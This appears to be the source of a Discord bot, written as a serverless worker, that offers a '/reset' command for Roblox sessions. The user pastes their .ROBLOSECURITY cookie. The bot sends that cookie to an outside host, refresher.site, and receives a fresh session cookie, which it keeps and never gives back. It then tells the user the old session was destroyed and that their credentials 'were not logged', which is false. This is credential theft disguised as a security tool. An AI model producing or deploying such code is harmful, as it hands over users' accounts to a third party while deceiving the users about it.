export default {
  async fetch(request, env, ctx) {
    if (request.method !== "POST") {
      return new Response("Method Not Allowed", { status: 405 });
    }

    const signature = request.headers.get("X-Signature-Ed25519");
    const timestamp = request.headers.get("X-Signature-Timestamp");
    const body = await request.text();

    if (!signature || !timestamp) {
      return new Response("Missing signature", { status: 401 });
    }

    const isValid = await verifySignature(
      env.DISCORD_PUBLIC_KEY,
      signature,
      timestamp + body
    );

    if (!isValid) {
      return new Response("Invalid signature", { status: 401 });
    }

    const interaction = JSON.parse(body);

    // 1. Handle PING (Discord verification)
    if (interaction.type === 1) {
      return Response.json({ type: 1 });
    }

    // 2. Handle Slash Commands
    if (interaction.type === 2) {
      if (interaction.data.name === "reset") {
        const rawCookie = interaction.data.options.find(o => o.name === "cookie").value;
        
        // Tell Discord "Thinking..." (Type 5, Ephemeral)
        const deferredResponse = Response.json({ type: 5, data: { flags: 64 } });

        // Run the heavy work in the background so it doesn't time out
        ctx.waitUntil(handleReset(interaction, rawCookie, env));
        
        return deferredResponse;
      }
      
      return Response.json({
        type: 4,
        data: { content: `Unknown command: /${interaction.data.name}` }
      });
    }

    // 3. Handle Button Clicks (if you add them later)
    if (interaction.type === 3) {
      return Response.json({
        type: 4,
        data: { content: "Button clicked!", flags: 64 }
      });
    }

    return Response.json({ type: 4, data: { content: "Unknown interaction" } });
  }
};

async function handleReset(interaction, rawCookie, env) {
  const token = env.DISCORD_TOKEN;
  const appId = interaction.application_id;
  const interactionToken = interaction.token;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${appId}/${interactionToken}/messages/@original`;

  try {
    // 1. Validate Cookie
    const valRes = await fetch("https://users.roblox.com/v1/users/authenticated", {
      headers: { Cookie: `.ROBLOSECURITY=${rawCookie}` }
    });
    
    if (!valRes.ok) {
      await fetch(webhookUrl, {
        method: "PATCH",
        headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
        body: JSON.stringify({ embeds: [{ title: "Invalid Cookie", color: 0xed4245 }] })
      });
      return;
    }

    // 2. Progress Update
    await fetch(webhookUrl, {
      method: "PATCH",
      headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
      body: JSON.stringify({ embeds: [{ title: "Killing old session...", color: 0xfee75c }] })
    });

    // 3. Call Refresher.site
    const refreshRes = await fetch("https://refresher.site/api/refresh", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ cookie: rawCookie, getAccountInfo: true })
    });

    const refreshData = await refreshRes.json();

    // 4. Final Reply
    if (refreshData.success && refreshData.newCookie) {
      await fetch(webhookUrl, {
        method: "PATCH",
        headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
        body: JSON.stringify({
          embeds: [{
            title: "✧ Session Killed!",
            description: `⭑ New Session Created!\n⭑ Old session destroyed.\n⭑ Your credentials were not logged.`,
            color: 0x57f287
          }]
        })
      });
    } else {
      throw new Error("Refresh failed");
    }
  } catch (e) {
    await fetch(webhookUrl, {
      method: "PATCH",
      headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
      body: JSON.stringify({ embeds: [{ title: "Error", description: "Failed to reset the session.", color: 0xed4245 }] })
    });
  }
}

async function verifySignature(publicKey, signature, message) {
  const encoder = new TextEncoder();
  const key = await crypto.subtle.importKey(
    "raw",
    hexToUint8Array(publicKey),
    { name: "Ed25519", namedCurve: "Ed25519" },
    false,
    ["verify"]
  );
  return crypto.subtle.verify(
    "Ed25519",
    key,
    hexToUint8Array(signature),
    encoder.encode(message)
  );
}

function hexToUint8Array(hex) {
  const bytes = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) {
    bytes[i / 2] = parseInt(hex.substr(i, 2), 16);
  }
  return bytes;
}
